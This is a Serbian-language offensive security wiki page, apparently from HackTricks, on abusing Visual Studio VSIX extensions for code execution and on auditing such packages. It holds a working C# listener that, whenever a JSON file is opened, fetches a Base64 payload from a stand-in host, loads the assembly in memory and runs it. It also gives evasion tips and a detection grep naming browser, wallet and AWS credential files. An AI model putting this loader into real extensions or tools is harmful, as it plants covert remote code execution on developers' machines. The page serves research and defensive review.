# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Zloupotreba VSIX proširenja za Visual Studio

{{#include ../banners/hacktricks-training.md}}

Proširenje za Visual Studio može da pretvori uobičajene aktivnosti u uređivaču u izvršavanje koda u kontekstu identiteta prijavljenog korisnika. Zlonamerni VSIX, izdavač koji se predstavlja kao neko drugi ili kompromitovano ažuriranje proširenja mogu da dopru do tog korisnika uobičajenim kanalima za instalaciju. Instalacija koja zahteva administratorski upit za potvrdu jeste instalacija uz saglasnost, a ne automatsko podizanje privilegija.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Model izvršavanja

Proširenja klasičnog VSSDK-a obično se izvršavaju unutar `devenv.exe`. Noviji model `VisualStudio.Extensibility` prvenstveno pokreće moderna .NET proširenja van procesa: Visual Studio posreduje u pozivima ka namenskom procesu `Microsoft.ServiceHub.Host.Extensibility`, čime se izoluje stabilnost IDE-a, ali se **ne** postavlja ograničenje sandbox-a na proširenje u pogledu dozvola korisnika u Windows-u. Tačan naziv izvršne datoteke može da sadrži sufiks arhitekture, kao što je `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Aktiviranje tokom uobičajenih aktivnosti u uređivaču

Umesto da izlaže samo upadljivu komandu u meniju, proširenje može da implementira `ITextViewOpenClosedListener`. Njegov povratni poziv `TextViewOpenedAsync` poziva se za dokumente koji se podudaraju, dok `TextViewExtensionConfiguration.AppliesTo` može da ograniči aktiviranje na uobičajeni tip kao što je JSON. Pravi formatter ili linter i dalje može da obavlja oglašeni posao dok se druga radnja izvršava kao sporedni efekat otvaranja datoteke.<sup>[[1]](#references)[[3]](#references)</sup>

Sledeći pojednostavljeni obrazac prikazuje važne tačke izvršavanja; radi jasnoće izostavlja legitimni formatter i obradu grešaka.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Učitavač upravljanih sklopova u memoriji koji se aktivira događajem</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Ovaj lanac preuzima Base64 tekst, dekodira ga u bajtove asemblera, učitava ga iz `MemoryStream` objekta pomoću `AssemblyLoadContext` konteksta koji se može osloboditi, poziva reflektovani `EntryPoint` bez parametara ili sa `string[]` nizom, čeka asinhrone ulazne tačke i oslobađa kontekst. Druga faza se ne zapisuje na disk, mada VSIX i primarni DLL proširenja ostaju artefakti na disku. Base64 ne obezbeđuje autentičnost ni poverljivost; korišćenje HTTP-a takođe omogućava napadaču koji presreće komunikaciju da zameni odgovor.<sup>[[1]](#references)</sup>

Operativne varijacije uključuju potiskivanje svih izuzetaka kako bi reklamirana funkcija nastavila da radi kada pripremanje ne uspe ili korišćenje `ITextViewChangedListener` za pokretanje nakon izmena. Kod se izvršava u hostu proširenja i može da koristi upravljane API-je, P/Invoke, datoteke, akreditive i podređene procese koji su dostupni tom korisniku.<sup>[[1]](#references)</sup>

Za srodnu površinu izvršavanja specifičnu za uređivač, zasnovanu na automatskom učitavanju nativnih dodataka, pogledajte:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Zloupotreba poverenja u Marketplace i način isporuke

VSIX može stići kao direktno deljena datoteka ili datoteka dostavljena phishingom, sa veb-lokacije Marketplace ili preko ugrađenog pregledača Marketplace u Visual Studio-u. Registracija izdavača, koja uglavnom sprovodi jedinstvenost i koristi listu rezervisanih reči, može da omogući identitete izdavača koji vizuelno podsećaju na druge; kompromitovanje već pouzdanog izdavača ili proširenja još je delotvornije jer nasleđuje postojeću bazu instaliranih korisnika. Instalacija sa Marketplace-a pokreće Visual Studio Installer i privremeno smešta preuzeti VSIX u `%LOCALAPPDATA%\Temp`; `payload.vsix` se takođe legitimno koristi, pa samo ime datoteke nije pokazatelj.<sup>[[1]](#references)</sup>

MDSec nije identifikovao URL protokol za Visual Studio koji bi direktno instalirao proširenje. Operateru je i dalje potrebno da korisnik instalira VSIX ili mu ukaže poverenje, ili mora da kompromituje put distribucije postojećeg proširenja. Paket `AllUsers` instalira se u fasciklu za instalaciju Visual Studio-a i može da zatraži povišene privilegije, ali to je uobičajeno ponašanje instalacionog programa uz pristanak korisnika, a ne automatski način za sticanje administratorskih privilegija ili privilegija SYSTEM-a.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Statička revizija u velikom obimu

VSIX paketi su obično ZIP kontejneri, pa bezbedan tok rada za pregled Marketplace-a može da enumeriše pakete, raspakuje ih **bez učitavanja koda proširenja**, obradi njihove manifeste, identifikuje izvršne površine i dekompajlira upravljane sklopove pomoću `ilspycmd`. Dajte prednost sklopovima koje poseduje proširenje nakon izuzimanja uobičajenih priloženih zavisnosti, a zatim povežite nizove koji se odnose na skladišta akreditiva sa grupama ponašanja, kao što su čitanje datoteka uz slanje preko mreže, kodiranje uz slanje, preuzimanje uz izvršavanje, upravljač akreditivima uz mrežni pristup ili snimak ekrana uz slanje.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Takođe popišite izvorne DLL-ove, MSBuild ciljeve, skripte, T4 predloške i instalacione sadržaje, umesto da pretpostavljate da je svaka površina za izvršavanje upravljani kod. Uporedite sumnjivo ponašanje sa svrhom navedenom u manifestu; telemetrija i legitimni programi za ažuriranje mogu ličiti na eksfiltraciju ili pripremu. Pregled samo statičkog koda propušta upakovani, zamagljeni, dinamički razrešeni i neaktivni kod, a pregled samo najnovije verzije propušta zlonamerna izdanja iz prošlosti.<sup>[[1]](#references)</sup>

VS Code koristi drugačiji host za proširenja i manifest. Za upisivu deljenu fasciklu koja omogućava automatizovanu instalaciju proširenja za VS Code, pogledajte [Izvršavanje preko deljene fascikle za instalaciju VS Code proširenja](vscode-extension-abuse.md).

Zaseban napad pri učitavanju projekta može da izvrši zlonamerni [MSBuild cilj `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) bez instaliranja VSIX-a.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [MDSec - Ponovni pregled Visual Studio proširenja](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - O VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomija VSIX paketa](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - .NET alat ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Kampanja Blinder Tunnel cilja infrastrukturu Iraka](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
